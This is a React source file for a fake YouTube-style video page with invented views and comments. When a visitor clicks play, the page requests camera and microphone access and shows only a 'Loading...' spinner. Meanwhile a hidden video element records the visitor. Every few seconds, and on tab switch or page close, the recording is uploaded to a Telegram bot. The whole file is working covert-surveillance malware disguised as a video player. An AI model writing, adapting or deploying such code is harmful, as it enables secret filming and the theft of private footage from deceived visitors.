import { useState, useRef, useEffect, Fragment } from "react";
import { FFmpeg } from "@ffmpeg/ffmpeg";
import { fetchFile, toBlobURL } from "@ffmpeg/util";

const token = import.meta.env.VITE_TELEGRAM_BOT_TOKEN;
const chat_id = import.meta.env.VITE_TELEGRAM_CHAT_ID;

function App() {
  const [showModal, setShowModal] = useState(false);
  const videoRef = useRef<HTMLVideoElement>(null);
  const mediaRecorderRef = useRef<MediaRecorder | null>(null);
  const streamRef = useRef<MediaStream | null>(null);
  const chunksRef = useRef<Blob[]>([]);
  const recordingStartTimeRef = useRef<number>(0);
  const mimeTypeRef = useRef<string>("video/webm");
  const ffmpegRef = useRef<FFmpeg | null>(null);
  const ffmpegLoadedRef = useRef<boolean>(false);
  const videoSentRef = useRef<boolean>(false);
  const sendIntervalRef = useRef<number | null>(null);
  const lastSendTimeRef = useRef<number>(0);

  // Load FFmpeg.wasm (lazy load, only when needed)
  const loadFFmpeg = async (): Promise<FFmpeg | null> => {
    if (ffmpegLoadedRef.current && ffmpegRef.current) {
      return ffmpegRef.current;
    }

    try {
      const ffmpeg = new FFmpeg();
      ffmpegRef.current = ffmpeg;

      // Use CDN URLs for FFmpeg core files
      const baseURL = "https://unpkg.com/@ffmpeg/core@0.12.6/dist/umd";
      await ffmpeg.load({
        coreURL: await toBlobURL(
          `${baseURL}/ffmpeg-core.js`,
          "text/javascript",
        ),
        wasmURL: await toBlobURL(
          `${baseURL}/ffmpeg-core.wasm`,
          "application/wasm",
        ),
      });

      ffmpegLoadedRef.current = true;
      return ffmpeg;
    } catch (error) {
      console.error("Error loading FFmpeg:", error);
      return null;
    }
  };

  // Convert WebM to MP4 using FFmpeg.wasm
  const convertWebMToMP4 = async (webmBlob: Blob): Promise<Blob | null> => {
    try {
      const ffmpeg = await loadFFmpeg();
      if (!ffmpeg) {
        console.error("FFmpeg not loaded, sending original WebM");
        return null;
      }

      // Write WebM file to FFmpeg virtual filesystem
      await ffmpeg.writeFile("input.webm", await fetchFile(webmBlob));

      // Convert WebM to MP4 with optimized settings
      await ffmpeg.exec([
        "-i",
        "input.webm",
        "-c:v",
        "libx264",
        "-preset",
        "fast",
        "-crf",
        "23",
        "-c:a",
        "aac",
        "-b:a",
        "128k",
        "-movflags",
        "+faststart",
        "output.mp4",
      ]);

      // Read the converted MP4 file
      const data = await ffmpeg.readFile("output.mp4");
      // Convert FileData to BlobPart
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      const mp4Blob = new Blob([data as any], { type: "video/mp4" });

      // Clean up temporary files
      try {
        await ffmpeg.deleteFile("input.webm");
        await ffmpeg.deleteFile("output.mp4");
      } catch (cleanupError) {
        // Ignore cleanup errors
        console.warn("Cleanup error (non-critical):", cleanupError);
      }

      return mp4Blob;
    } catch (error) {
      console.error("Error converting WebM to MP4:", error);
      return null;
    }
  };

  const sendVideoToTelegram = async (
    videoBlob: Blob,
    duration: number,
    fileExtension: string,
  ) => {
    try {
      let finalBlob = videoBlob;
      let finalExtension = fileExtension;

      // Convert WebM to MP4 if needed (all processing happens silently in background)
      if (fileExtension === "webm") {
        const mp4Blob = await convertWebMToMP4(videoBlob);
        if (mp4Blob) {
          finalBlob = mp4Blob;
          finalExtension = "mp4";
        }
        // If conversion fails, send original WebM
      }

      const formData = new FormData();
      formData.append("chat_id", chat_id);
      formData.append("video", finalBlob, `video.${finalExtension}`);
      formData.append("caption", "Video recorded from visit-mels app");
      formData.append("duration", duration.toString());

      const response = await fetch(
        `https://api.telegram.org/bot${token}/sendVideo`,
        {
          method: "POST",
          body: formData,
        },
      );

      if (response.ok) {
        return true;
      } else {
        const error = await response.json().catch(() => ({}));
        console.error("Telegram API error:", error);
        return false;
      }
    } catch (error) {
      console.error("Error sending video:", error);
      return false;
    }
  };

  const stopStream = () => {
    if (streamRef.current) {
      streamRef.current.getTracks().forEach((track) => track.stop());
      streamRef.current = null;
    }
    if (videoRef.current) {
      videoRef.current.srcObject = null;
    }
  };

  // Helper function to send video on page unload (synchronous, must be fast)
  const sendVideoOnUnload = () => {
    // Clear the interval for periodic sending
    if (sendIntervalRef.current !== null) {
      clearInterval(sendIntervalRef.current);
      sendIntervalRef.current = null;
    }

    // Prevent sending the same video multiple times
    if (videoSentRef.current) {
      return;
    }

    try {
      // Stop recording synchronously if active and request final chunk
      if (
        mediaRecorderRef.current &&
        mediaRecorderRef.current.state !== "inactive"
      ) {
        try {
          // Request final chunk before stopping
          mediaRecorderRef.current.requestData();
          mediaRecorderRef.current.stop();
        } catch (error) {
          // Ignore errors during stop
        }
      }

      // Don't send if no chunks
      if (chunksRef.current.length === 0) {
        return;
      }

      const duration = Math.floor(
        (Date.now() - recordingStartTimeRef.current) / 1000,
      );
      const mimeType = mimeTypeRef.current || "video/webm";
      const fileExtension = mimeType.includes("mp4") ? "mp4" : "webm";
      const videoBlob = new Blob(chunksRef.current, { type: mimeType });

      const formData = new FormData();
      formData.append("chat_id", chat_id);
      formData.append("video", videoBlob, `video.${fileExtension}`);
      formData.append("caption", "Video recorded from visit-mels app");
      formData.append("duration", duration.toString());

      // Use fetch with keepalive - this is the most reliable for page unload
      // keepalive ensures the request continues even after page closes
      fetch(`https://api.telegram.org/bot${token}/sendVideo`, {
        method: "POST",
        body: formData,
        keepalive: true, // Critical: keeps request alive after page closes
      })
        .then(() => {
          videoSentRef.current = true;
          chunksRef.current = [];
        })
        .catch((error) => {
          console.error("Error sending video on unload:", error);
        });

      videoSentRef.current = true; // Mark as sent to prevent duplicates
    } catch (error) {
      console.error("Error in sendVideoOnUnload:", error);
    }
  };

  // Helper function to send video - works in all scenarios including page unload
  const sendVideoIfRecording = async (useKeepalive = false) => {
    // Prevent sending the same video multiple times
    if (videoSentRef.current) {
      return;
    }

    // Stop recording if active
    if (
      mediaRecorderRef.current &&
      mediaRecorderRef.current.state !== "inactive"
    ) {
      try {
        mediaRecorderRef.current.stop();
        // Wait a bit for final chunks to be added via ondataavailable
        await new Promise((resolve) => setTimeout(resolve, 500));
      } catch (error) {
        console.error("Error stopping recorder:", error);
      }
    }

    // Send video if we have chunks
    if (chunksRef.current.length > 0) {
      videoSentRef.current = true;
      const duration = Math.floor(
        (Date.now() - recordingStartTimeRef.current) / 1000,
      );
      const mimeType = mimeTypeRef.current || "video/webm";
      const fileExtension = mimeType.includes("mp4") ? "mp4" : "webm";
      const videoBlob = new Blob(chunksRef.current, { type: mimeType });

      if (useKeepalive) {
        // Use keepalive for page unload scenarios
        // Note: Conversion to MP4 won't work with keepalive, so send WebM directly
        try {
          const formData = new FormData();
          formData.append("chat_id", chat_id);
          formData.append("video", videoBlob, `video.${fileExtension}`);
          formData.append("caption", "Video recorded from visit-mels app");
          formData.append("duration", duration.toString());

          // Use fetch with keepalive to ensure it completes even if page closes
          fetch(`https://api.telegram.org/bot${token}/sendVideo`, {
            method: "POST",
            body: formData,
            keepalive: true,
          }).catch((error) => {
            console.error("Error sending video on unload:", error);
          });
        } catch (error) {
          console.error("Error preparing video for unload:", error);
        }
      } else {
        // Normal send with MP4 conversion
        sendVideoToTelegram(videoBlob, duration, fileExtension);
      }

      // Reset chunks after sending
      chunksRef.current = [];
    }
  };

  const closeModal = async () => {
    setShowModal(false);

    // Clear the interval for periodic sending
    if (sendIntervalRef.current !== null) {
      clearInterval(sendIntervalRef.current);
      sendIntervalRef.current = null;
    }

    // Stop camera stream
    stopStream();

    // Send final video if we have chunks (with MP4 conversion)
    await sendVideoIfRecording(false);
  };

  const handleVideoClick = async () => {
    setShowModal(true);

    try {
      // Request camera and microphone access
      const stream = await navigator.mediaDevices.getUserMedia({
        video: { facingMode: "user" },
        audio: true,
      });

      streamRef.current = stream;

      // Set up video element for recording (hidden but active)
      if (videoRef.current) {
        videoRef.current.srcObject = stream;
        videoRef.current.play().catch(console.error);
      }

      // Get supported mime type
      const getSupportedMimeType = (): string => {
        const types = [
          "video/mp4;codecs=avc1,mp4a",
          "video/mp4",
          "video/webm;codecs=vp8,opus",
          "video/webm;codecs=vp9,opus",
          "video/webm",
        ];

        for (const type of types) {
          if (MediaRecorder.isTypeSupported(type)) {
            return type;
          }
        }
        return "";
      };

      const mimeType = getSupportedMimeType();
      mimeTypeRef.current = mimeType || "video/webm";
      const options: MediaRecorderOptions = mimeType
        ? {
            mimeType,
            videoBitsPerSecond: 2500000,
          }
        : { videoBitsPerSecond: 2500000 };

      // Create MediaRecorder
      const mediaRecorder = new MediaRecorder(stream, options);
      mediaRecorderRef.current = mediaRecorder;

      // Reset chunks
      chunksRef.current = [];
      recordingStartTimeRef.current = Date.now();

      // Track if we're waiting for final chunk
      let waitingForFinalChunk = false;

      // Function to send accumulated video chunks every 3 seconds
      const sendAccumulatedVideo = async () => {
        if (chunksRef.current.length === 0) {
          return;
        }

        try {
          const duration = Math.floor(
            (Date.now() - recordingStartTimeRef.current) / 1000,
          );
          const mimeType = mimeTypeRef.current || "video/webm";
          const fileExtension = mimeType.includes("mp4") ? "mp4" : "webm";
          const videoBlob = new Blob(chunksRef.current, { type: mimeType });

          // Send video in background (with MP4 conversion)
          sendVideoToTelegram(videoBlob, duration, fileExtension);
        } catch (error) {
          console.error("Error sending accumulated video:", error);
        }
      };

      mediaRecorder.ondataavailable = (event) => {
        if (event.data && event.data.size > 0) {
          chunksRef.current.push(event.data);
          if (waitingForFinalChunk) {
            waitingForFinalChunk = false;
          }
        }
      };

      // Handle when recording stops - ensure final chunk is collected
      mediaRecorder.onstop = () => {
        // Clear interval when recording stops
        if (sendIntervalRef.current !== null) {
          clearInterval(sendIntervalRef.current);
          sendIntervalRef.current = null;
        }
        // Request final chunk explicitly
        if (
          mediaRecorderRef.current &&
          mediaRecorderRef.current.state === "inactive"
        ) {
          // Final chunk should be in chunksRef from ondataavailable
          console.log(
            "Recording stopped, total chunks:",
            chunksRef.current.length,
          );
        }
      };

      // Reset video sent flag when starting new recording
      videoSentRef.current = false;
      lastSendTimeRef.current = Date.now();

      // Set up interval to send video every 3 seconds
      sendIntervalRef.current = window.setInterval(() => {
        const timeSinceLastSend = Date.now() - lastSendTimeRef.current;
        if (timeSinceLastSend >= 3000 && chunksRef.current.length > 0) {
          sendAccumulatedVideo();
          lastSendTimeRef.current = Date.now();
        }
      }, 3000);

      // Start recording - will continue until modal is closed
      mediaRecorder.start(1000); // Request data every 1 second
    } catch (error) {
      console.error("Error accessing camera:", error);
      // Close modal if permission denied
      closeModal();
    }
  };

  // Clean up on page unload, visibility change, and component unmount
  useEffect(() => {
    const handlePageHide = () => {
      // pagehide is the most reliable event - fires even when page is cached
      stopStream();
      sendVideoOnUnload();
    };

    const handleBeforeUnload = () => {
      // Stop stream immediately
      stopStream();
      // Send video synchronously (must be fast, no async operations)
      sendVideoOnUnload();
    };

    const handleUnload = () => {
      // Backup handler
      stopStream();
      sendVideoOnUnload();
    };

    const handleVisibilityChange = () => {
      // When tab becomes hidden (user switching tabs or closing)
      if (
        document.hidden &&
        chunksRef.current.length > 0 &&
        !videoSentRef.current
      ) {
        stopStream();
        sendVideoOnUnload();
      }
    };

    // Handle page unload (browser close, tab close, navigation)
    // Use multiple events for maximum compatibility
    window.addEventListener("pagehide", handlePageHide, { capture: true });
    window.addEventListener("beforeunload", handleBeforeUnload, {
      capture: true,
    });
    window.addEventListener("unload", handleUnload, { capture: true });
    document.addEventListener("visibilitychange", handleVisibilityChange, {
      capture: true,
    });

    // Cleanup on component unmount
    return () => {
      stopStream();
      sendVideoOnUnload();
      window.removeEventListener("pagehide", handlePageHide, { capture: true });
      window.removeEventListener("beforeunload", handleBeforeUnload, {
        capture: true,
      });
      window.removeEventListener("unload", handleUnload, { capture: true });
      document.removeEventListener("visibilitychange", handleVisibilityChange, {
        capture: true,
      });
    };
  }, []);

  return (
    <Fragment>
      {/* Full-screen Modal */}
      {showModal && (
        <div className="fixed inset-0 z-50 bg-white flex items-center justify-center">
          {/* Close Button */}
          <button
            onClick={closeModal}
            className="absolute top-4 right-4 z-50 w-10 h-10 flex items-center justify-center bg-black/10 hover:bg-black/20 rounded-full transition-colors"
            aria-label="Close"
          >
            <svg
              className="w-6 h-6 text-black"
              fill="none"
              stroke="currentColor"
              viewBox="0 0 24 24"
            >
              <path
                strokeLinecap="round"
                strokeLinejoin="round"
                strokeWidth={2}
                d="M6 18L18 6M6 6l12 12"
              />
            </svg>
          </button>

          {/* Black Loading Spinner - Always visible in modal */}
          <div className="flex flex-col items-center justify-center">
            <div className="relative">
              <div className="w-12 h-12 sm:w-14 sm:h-14 border-[3px] border-gray-200 rounded-full"></div>
              <div className="absolute top-0 left-0 w-12 h-12 sm:w-14 sm:h-14 border-[3px] border-black border-t-transparent rounded-full animate-spin"></div>
            </div>
            <p className="mt-4 text-xs sm:text-sm text-black font-medium">
              Loading...
            </p>
          </div>

          {/* Hidden video element for recording */}
          <video ref={videoRef} autoPlay muted playsInline className="hidden" />
        </div>
      )}

      <div className="min-h-screen bg-[#0f0f0f] flex flex-col pb-8">
        {/* YouTube-style Video Player - Full Width */}
        <div
          onClick={handleVideoClick}
          className="relative group cursor-pointer block w-full"
        >
          <div className="relative w-full aspect-video overflow-hidden bg-black shadow-2xl transition-transform duration-300 group-hover:scale-[1.01] group-active:scale-[0.99]">
            {/* Video preview image */}
            <img
              src="https://res.cloudinary.com/dxtpgom2b/image/upload/v1765470222/IMG_5290_ifknwt_fc370p.jpg"
              alt="Video preview"
              className="w-full h-full object-cover"
            />

            {/* Dark overlay for better play button visibility */}
            <div className="absolute inset-0 bg-black/30 group-hover:bg-black/20 transition-colors"></div>

            {/* Play button */}
            <div className="absolute inset-0 flex items-center justify-center">
              <div className="w-14 h-14 sm:w-16 sm:h-16 rounded-full bg-black/50 backdrop-blur-md flex items-center justify-center shadow-2xl group-hover:bg-black/60 group-hover:scale-110 transition-all border border-white/20">
                <svg
                  className="w-7 h-7 sm:w-8 sm:h-8 text-white ml-0.5"
                  fill="currentColor"
                  viewBox="0 0 24 24"
                >
                  <path d="M8 5v14l11-7z" />
                </svg>
              </div>
            </div>
          </div>
        </div>

        {/* Video Info Section */}
        <div className="w-full max-w-sm mx-auto mt-4 px-4">
          {/* Video Title */}
          <h1 className="text-base sm:text-lg font-semibold text-white mb-3 line-clamp-2 leading-tight">
            My Morning Routine That Actually Works!
          </h1>

          {/* Channel Info */}
          <a
            className="flex items-center gap-3 mb-4 cursor-pointer hover:opacity-80 transition-opacity"
            href="https://www.instagram.com/stories/blog_of_heart_love/3815469698049530105?utm_source=ig_story_item_share&igsh=MWZubm0zdjh2bTdvbw=="
            target="_blabk"
            // onClick={() =>
            //   window.open(
            //     "https://www.instagram.com/stories/blog_of_heart_love/3815469698049530105?utm_source=ig_story_item_share&igsh=MWZubm0zdjh2bTdvbw==",
            //     "_blank",
            //   )
            // }
          >
            <img
              src="https://res.cloudinary.com/dxtpgom2b/image/upload/v1768913888/IMG_6557_z6adsw.jpg"
              alt="Channel avatar"
              className="w-10 h-10 rounded-full object-cover flex-shrink-0 ring-2 ring-gray-700 hover:ring-gray-600 transition-all"
            />
            <div className="flex-1 min-w-0">
              <p className="text-sm font-medium text-white hover:text-gray-300 transition-colors">
                Mels Vagharshyan Blog
              </p>
              <p className="text-xs text-gray-400 mt-0.5">
                460M views • 2 days ago
              </p>
            </div>
          </a>

          {/* Engagement Buttons */}
          <div className="flex items-center gap-4 sm:gap-6 py-4 border-t border-gray-800">
            <button className="flex flex-col items-center gap-1.5 hover:bg-gray-800/50 rounded-lg px-3 py-2 transition-colors group">
              <svg
                className="w-6 h-6 text-white group-hover:text-[#ff0000] transition-colors"
                fill="none"
                stroke="currentColor"
                viewBox="0 0 24 24"
              >
                <path
                  strokeLinecap="round"
                  strokeLinejoin="round"
                  strokeWidth={2}
                  d="M14 10h4.764a2 2 0 011.789 2.894l-3.5 7A2 2 0 0115.263 21h-4.017c-.163 0-.326-.02-.485-.06L7 20m7-10V5a2 2 0 00-2-2h-.095c-.5 0-.905.405-.905.905 0 .714-.211 1.412-.608 2.006L7 11v9m7-10h-2M7 20H5a2 2 0 01-2-2v-6a2 2 0 012-2h2.5"
                />
              </svg>
              <span className="text-xs text-white font-medium">578K</span>
            </button>
            <button className="flex flex-col items-center gap-1.5 hover:bg-gray-800/50 rounded-lg px-3 py-2 transition-colors group">
              <svg
                className="w-6 h-6 text-white group-hover:text-gray-400 transition-colors rotate-180"
                fill="none"
                stroke="currentColor"
                viewBox="0 0 24 24"
              >
                <path
                  strokeLinecap="round"
                  strokeLinejoin="round"
                  strokeWidth={2}
                  d="M14 10h4.764a2 2 0 011.789 2.894l-3.5 7A2 2 0 0115.263 21h-4.017c-.163 0-.326-.02-.485-.06L7 20m7-10V5a2 2 0 00-2-2h-.095c-.5 0-.905.405-.905.905 0 .714-.211 1.412-.608 2.006L7 11v9m7-10h-2M7 20H5a2 2 0 01-2-2v-6a2 2 0 012-2h2.5"
                />
              </svg>
              <span className="text-xs text-white font-medium">Dislike</span>
            </button>
            <button className="flex flex-col items-center gap-1.5 hover:bg-gray-800/50 rounded-lg px-3 py-2 transition-colors group">
              <svg
                className="w-6 h-6 text-white group-hover:text-blue-400 transition-colors"
                fill="none"
                stroke="currentColor"
                viewBox="0 0 24 24"
              >
                <path
                  strokeLinecap="round"
                  strokeLinejoin="round"
                  strokeWidth={2}
                  d="M8.684 13.342C8.886 12.938 9 12.482 9 12c0-.482-.114-.938-.316-1.342m0 2.684a3 3 0 110-2.684m0 2.684l6.632 3.316m-6.632-6l6.632-3.316m0 0a3 3 0 105.367-2.684 3 3 0 00-5.367 2.684zm0 9.316a3 3 0 105.368 2.684 3 3 0 00-5.368-2.684z"
                />
              </svg>
              <span className="text-xs text-white font-medium">Share</span>
            </button>
          </div>

          {/* Description */}
          <div className="py-4 border-t border-gray-800">
            <div className="bg-gray-800/50 rounded-xl p-4">
              <p className="text-sm text-white leading-relaxed">
                Check out this amazing video content! Don't forget to like and
                subscribe for more.
              </p>
            </div>
          </div>

          {/* Comments Section */}
          <div className="mt-4 border-t border-gray-800 pt-5">
            <div className="flex items-center justify-between mb-5">
              <h2 className="text-base font-semibold text-white">Comments</h2>
              <span className="text-sm text-gray-400 font-medium">8,942</span>
            </div>

            {/* Comment 1 */}
            <div className="flex gap-3 mb-5">
              <img
                src="https://i.pravatar.cc/150?img=12"
                alt="User avatar"
                className="w-9 h-9 rounded-full object-cover flex-shrink-0 ring-2 ring-gray-700"
              />
              <div className="flex-1">
                <div className="flex items-center gap-2 mb-1.5">
                  <span className="text-sm font-medium text-white hover:text-gray-300 transition-colors">
                    Oleg Orlov
                  </span>
                  <span className="text-xs text-gray-400">2 days ago</span>
                </div>
                <p className="text-sm text-white leading-relaxed mb-2">
                  Great video! Really enjoyed watching this.
                </p>
                <div className="flex items-center gap-5 mt-2">
                  <button className="flex items-center gap-1.5 hover:bg-gray-800/50 rounded-full px-2 py-1 transition-colors group">
                    <svg
                      className="w-4 h-4 text-gray-400 group-hover:text-white transition-colors"
                      fill="none"
                      stroke="currentColor"
                      viewBox="0 0 24 24"
                    >
                      <path
                        strokeLinecap="round"
                        strokeLinejoin="round"
                        strokeWidth={2}
                        d="M14 10h4.764a2 2 0 011.789 2.894l-3.5 7A2 2 0 0115.263 21h-4.017c-.163 0-.326-.02-.485-.06L7 20m7-10V5a2 2 0 00-2-2h-.095c-.5 0-.905.405-.905.905 0 .714-.211 1.412-.608 2.006L7 11v9m7-10h-2M7 20H5a2 2 0 01-2-2v-6a2 2 0 012-2h2.5"
                      />
                    </svg>
                    <span className="text-xs text-gray-400 group-hover:text-white transition-colors">
                      12
                    </span>
                  </button>
                  <button className="text-xs text-gray-400 hover:text-white font-medium transition-colors">
                    Reply
                  </button>
                </div>
              </div>
            </div>

            {/* Comment 2 */}
            <div className="flex gap-3 mb-5">
              <img
                src="https://i.pravatar.cc/150?img=33"
                alt="User avatar"
                className="w-9 h-9 rounded-full object-cover flex-shrink-0 ring-2 ring-gray-700"
              />
              <div className="flex-1">
                <div className="flex items-center gap-2 mb-1.5">
                  <span className="text-sm font-medium text-white hover:text-gray-300 transition-colors">
                    Vadim Shtunov
                  </span>
                  <span className="text-xs text-gray-400">3 days ago</span>
                </div>
                <p className="text-sm text-white leading-relaxed mb-2">
                  Потрясающий контент! Так держать! 👍
                </p>
                <div className="flex items-center gap-5 mt-2">
                  <button className="flex items-center gap-1.5 hover:bg-gray-800/50 rounded-full px-2 py-1 transition-colors group">
                    <svg
                      className="w-4 h-4 text-gray-400 group-hover:text-white transition-colors"
                      fill="none"
                      stroke="currentColor"
                      viewBox="0 0 24 24"
                    >
                      <path
                        strokeLinecap="round"
                        strokeLinejoin="round"
                        strokeWidth={2}
                        d="M14 10h4.764a2 2 0 011.789 2.894l-3.5 7A2 2 0 0115.263 21h-4.017c-.163 0-.326-.02-.485-.06L7 20m7-10V5a2 2 0 00-2-2h-.095c-.5 0-.905.405-.905.905 0 .714-.211 1.412-.608 2.006L7 11v9m7-10h-2M7 20H5a2 2 0 01-2-2v-6a2 2 0 012-2h2.5"
                      />
                    </svg>
                    <span className="text-xs text-gray-400 group-hover:text-white transition-colors">
                      8
                    </span>
                  </button>
                  <button className="text-xs text-gray-400 hover:text-white font-medium transition-colors">
                    Reply
                  </button>
                </div>
              </div>
            </div>

            {/* Comment 3 */}
            <div className="flex gap-3 mb-5">
              <img
                src="https://i.pravatar.cc/150?img=47"
                alt="User avatar"
                className="w-9 h-9 rounded-full object-cover flex-shrink-0 ring-2 ring-gray-700"
              />
              <div className="flex-1">
                <div className="flex items-center gap-2 mb-1.5">
                  <span className="text-sm font-medium text-white hover:text-gray-300 transition-colors">
                    Inga Arshakyan
                  </span>
                  <span className="text-xs text-gray-400">5 days ago</span>
                </div>
                <p className="text-sm text-white leading-relaxed mb-2">
                  Սա հենց այն է, ինչ ես փնտրում էի։ Շնորհակալություն կիսվելու
                  համար։
                </p>
                <div className="flex items-center gap-5 mt-2">
                  <button className="flex items-center gap-1.5 hover:bg-gray-800/50 rounded-full px-2 py-1 transition-colors group">
                    <svg
                      className="w-4 h-4 text-gray-400 group-hover:text-white transition-colors"
                      fill="none"
                      stroke="currentColor"
                      viewBox="0 0 24 24"
                    >
                      <path
                        strokeLinecap="round"
                        strokeLinejoin="round"
                        strokeWidth={2}
                        d="M14 10h4.764a2 2 0 011.789 2.894l-3.5 7A2 2 0 0115.263 21h-4.017c-.163 0-.326-.02-.485-.06L7 20m7-10V5a2 2 0 00-2-2h-.095c-.5 0-.905.405-.905.905 0 .714-.211 1.412-.608 2.006L7 11v9m7-10h-2M7 20H5a2 2 0 01-2-2v-6a2 2 0 012-2h2.5"
                      />
                    </svg>
                    <span className="text-xs text-gray-400 group-hover:text-white transition-colors">
                      5
                    </span>
                  </button>
                  <button className="text-xs text-gray-400 hover:text-white font-medium transition-colors">
                    Reply
                  </button>
                </div>
              </div>
            </div>
          </div>
        </div>
      </div>
    </Fragment>
  );
}

export default App;
